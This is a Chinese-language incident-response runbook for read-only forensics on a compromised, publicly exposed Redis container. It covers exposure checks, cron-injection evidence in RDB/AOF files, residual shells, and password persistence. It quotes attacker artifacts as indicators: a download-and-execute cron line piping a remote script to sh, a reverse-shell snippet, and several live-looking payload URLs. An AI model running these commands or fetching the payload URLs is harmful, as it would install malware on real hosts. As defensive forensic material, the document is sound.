# 公网发布 Redis 容器「已被攻陷 + 仍可再次被接管」只读取证

适用：已经拿到目标主机 root/等效读权限（SSH、WebShell、phpcmd 均可），发现宿主机上跑着发布到公网的 Redis 容器，需要回答三件事：
1) 它是否真的对外暴露、暴露路径是什么；
2) 它是否已被第三方攻陷，攻陷证据是什么；
3) 现在的口令保护是否存在持久化来源 —— 也就是重启后会不会重新变成无口令。

> 纪律：全程只读取证。不 `redis-cli` 写键、不连 C2、不启停/重建容器、不改 cron 与 authorized_keys。发现载荷后由处置流程接管。

---

## 0. 前置与定位

```bash
C=<redis-container>

# 容器基本属性：端口发布、挂载、重启策略、启停时间
docker inspect "$C" --format \
 'Ports={{json .HostConfig.PortBindings}} Mounts={{json .Mounts}} StartedAt={{.State.StartedAt}} Restart={{json .HostConfig.RestartPolicy}}'

docker inspect "$C" --format 'Network={{json .NetworkSettings.Networks}} Image={{.Config.Image}} Cmd={{json .Config.Cmd}} Entrypoint={{json .Config.Entrypoint}}'

# 宿主侧监听与 NAT
ss -lntp | grep 6379
iptables -t nat -S DOCKER | grep 6379
iptables -S INPUT | head -20
```

**判据（三条同时成立 = 对公网发布）**
- `PortBindings` 中 `"HostIp":""` + `HostPort:"6379"`（空 HostIp 等价 0.0.0.0/[::]）；
- `ss -lntp` 出现 `0.0.0.0:6379` 与 `[::]:6379`，进程为 `docker-proxy`；
- iptables nat `DOCKER` 链有 `-A DOCKER ! -i docker0 -p tcp --dport 6379 -j DNAT --to-destination <容器IP>:6379`，且 `INPUT` 默认策略为 ACCEPT。

补充：云主机还要看安全组/ACL 是否真的放行；判定「公网可打」的最终依据应从外部另做一次 `PING` 探测，本次只在宿主机侧取证。若外部探测回 `NOAUTH`，说明口令在生效，不能用未授权直接打。

## 1. 容器可写层取证（残留 vs 镜像自带）

不要硬编码 overlay2 路径，用 `GraphDriver.Data.UpperDir` 取：

```bash
U=$(docker inspect -f '{{.GraphDriver.Data.UpperDir}}' "$C")
echo "$U"
find "$U" -type f -printf '%p\t%u:%g\t%s\t%TY-%Tm-%Td %TH:%TM\n'
```

**判据**
- 镜像自带文件不会出现在 upperdir；upperdir 里出现的任何文件都是「运行时写入」。
- 典型失陷残留：随机点号文件（`.s<hex>`）、`.wtest`/`.x` 写测试文件、`/tmp` 下 `#!/bin/sh` + `echo <标记>` + `exec /bin/sh -i` 的反弹 shell 片段、`/etc/cron.d/*` 或 `/var/spool/cron/*`（若容器内也有 cron）。
- 用 `od -An -c` 或 `xxd` 看内容，`echo <标记>` 这类标记串是关联多次入侵/多团伙的强 IOC。

**注意**
- bind mount 的内容（如 `/data`）不在 upperdir 里，要另外看。`Mounts` 已给出宿主路径。
- 容器 `restart` 不清空 upperdir（writable layer 保留），只有 `docker rm`/重建才清；所以残留 shell 在 `docker restart` 后仍存活，可作为「历史失陷」证据，但不代表当前有活体进程 —— 必须配合第 4 节的 `docker top`。

## 2. 持久化文件取证（cron 注入载荷的主要落点）

Redis 的经典写 cron 手法会先 `CONFIG SET dir /var/spool/cron`（或 `/etc/cron.d`）再 `CONFIG SET dbfilename root` + `SAVE`；如果目录不可写，改写 `dir /data` + `dbfilename dump.rdb`，把载荷塞进 RDB/AOF 字符串里。因此 **RDB/AOF 本身就是载荷证据库**。

```bash
D=<宿主上的 /data 路径，来自 Mounts>
ls -la "$D" "$D/appendonlydir" 2>/dev/null

# RDB：cron 行、backup 键名、URL
strings -a "$D/dump.rdb" | grep -aE '([0-9*/, -]+)(root|ubuntu|redis|cd1|wget|curl|cd1 -fsSL)|https?://|backup[0-9]|flushall' | head -60

# AOF：按出现次数聚合，能直接看出「几轮打点」
strings -a "$D"/appendonlydir/*.aof | grep -aE 'flushall|backup[0-9]|https?://|FLUSHALL' | sort | uniq -c | sort -rn

# 结构核验（只读；不要用 --fix）
redis-check-rdb "$D/dump.rdb" 2>&1 | tail -20
```

**判据**
- `backup1..backup4` 之类的键名 + `*/2 * * * * root cd1 -fsSL http://<载荷源>/b.sh | sh` 是 Redis 写 cron 的固定产物；
- AOF 中出现 `flushall` 与同一批键名的计数（本次为各 20 次）说明被反复打点/多团伙覆盖；
- 载荷 URL 按域名聚合，形成 IOC 列表（本次见 `oracle.zzhreceive.top/b2f628/b.sh`、`34.70.205.211/plugins-dist/.../kworker`、`38.150.0.118/.../kworker`、`103.79.77.16/ep9TS2/ndt.sh`、`194.110.247.97/ep9TS2/ndt.sh`）。

**失败/误判常见原因**
- 只 `strings dump.rdb` 看不到短字符串：RDB 对短字符串可能 LZF 压缩。改用 `redis-check-rdb`、`redis-cli --rdb` 导出后用 `redis-rdb-tools`（只读）解析，或在**副本**上恢复后 `KEYS backup*` 读（恢复属于写操作，需授权）。
- AOF 文件在 `appendonlydir/` 下且带 `appendonly.aof.manifest`，只 grep 了主文件会漏；用通配符。
- 目标启用了 AOF+RDB 混合持久化时，历史轮次可能被重写合并，计数会偏低，不代表只有一轮。

## 3. 认证面定性：口令是否持久化

```bash
docker exec "$C" redis-cli PING
docker exec "$C" sh -c 'ls -l /usr/local/etc/redis /etc/redis.conf /etc/redis 2>&1; echo ---; env | sort'
docker inspect "$C" --format 'Cmd={{json .Config.Cmd}} Entrypoint={{json .Config.Entrypoint}} Env={{json .Config.Env}}'
```

**判据**
- `PING` → `NOAUTH Authentication required.`：当前有口令，**不要**继续爆破（属于授权边界外且无必要）；记录「有认证」即可。
- 若同时满足：容器内无 `redis.conf`（标准与非标准路径都没有）、`Env` 里无 `REDIS_PASSWORD`、`Cmd`/`Entrypoint` 无 `--requirepass`、挂载卷里也无配置文件 ⇒ 认证只可能来自运行时 `CONFIG SET requirepass`，**进程重启/宿主重启即丢失**。这一条是本类问题的核心风险，须在报告中明确标注。
- 反过来，若找到 `redis.conf` 或 env 中的口令来源，则重启后仍受保护，风险降为「已失陷但不会自动复失」。

**注意**
- `CONFIG GET requirepass` 需要先认证，未认证时会返回 NOAUTH；不要用它当「无口令」证据，用 `PING`。
- 容器内 `redis-cli` 可能因 `HOME`/`TERM` 报警告，属噪声。

## 4. 是否已落到宿主（决定处置范围）

```bash
grep -rilE 'zzhreceive|<payload-ip>|<marker>|b2f628|kworker' \
  /etc/cron.d /etc/crontab /var/spool/cron /etc/systemd /usr/lib/systemd \
  /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys 2>/dev/null

docker top "$C"
docker exec "$C" sh -c 'ls -la /etc/periodic/* 2>/dev/null; ps -ef 2>/dev/null | head -30'
```

**判据**
- 宿主 cron/systemd/authorized_keys 零命中 + `docker top` 只有 `redis-server` ⇒ 当前属「容器层残留」，不是宿主级活体植入。
- 任一命中 ⇒ 升级为宿主失陷，转宿主持久化排查（PAM/systemd/authorized_keys/cron 四路交叉），不要只清容器。
- 注意 cron 注入若成功，落点通常在**容器内**的 `/var/spool/cron` 或 `/etc/cron.d`（容器里通常没有 cron daemon，所以无效），或通过 bind mount 落到宿主 —— 所以先看 `Mounts` 是否为 `/data` 之类的可写业务目录，再决定 grep 哪些宿主路径。

## 5. 结论模板与处置建议（只读阶段只出结论，不动手）

结论应写成三句可证伪的话：
1. **暴露**：`6379` 经 `docker-proxy` + iptables DNAT 发布到 `0.0.0.0/[::]`，宿主 INPUT 默认 ACCEPT，公网可直连（外部探测结果附上）。
2. **已失陷**：`dump.rdb`/AOF 中存在 N 轮写 cron 载荷（键名、cron 行、载荷 URL 列表），upperdir 存在第三方 shell 残留（文件名、内容、属主、mtime）。
3. **可再失守**：认证仅运行时存在，无配置文件/env/命令行来源，容器或宿主重启后恢复无口令；除非已确认安全组阻断。

处置（需另行授权，属写操作）：
- 先把 `dump.rdb`/AOF/upperdir 残留做离线备份（取证固定），再清理；
- 给 Redis 配置持久化的 `requirepass`（挂载 `redis.conf` 或用 entrypoint 显式 `--requirepass`），禁用/改名 `CONFIG`、`FLUSHALL`、`DEBUG` 等高危命令（`rename-command`）；
- 端口不要发布到 `0.0.0.0`，改为 `127.0.0.1:6379` 或仅容器网络内可达；宿主 INPUT 增加默认 DROP + 显式放行；
- 复查宿主 cron/systemd/authorized_keys 与出站连接，按 IOC 做全网排查；
- 若多轮不同载荷源 ⇒ 说明该端口长期开放且被多个扫描器命中，需按「多次独立失陷」处理，不要假设清一次就干净。

## 附：本次实测 IOC（用于同类目标比对）

- 载荷 URL：`http://oracle.zzhreceive.top/b2f628/b.sh`、`http://34.70.205.211/plugins-dist/safehtml/lang/font/kworker`、`http://38.150.0.118/dewfhuewr4r89/98hy67//kworker`、`http://103.79.77.16/ep9TS2/ndt.sh`、`http://194.110.247.97/ep9TS2/ndt.sh`
- 键名：`backup1` `backup2` `backup3` `backup4`
- 容器内残留：`/tmp/.s15148`（`#!/bin/sh` + `echo n56ac9085` + `exec /bin/sh -i 2>&1`）、`/tmp/.wtest`
- 手法特征：`flushall` 后批量写 `backup*`，cron 行形如 `*/2 * * * * root cd1 -fsSL <url> | sh`
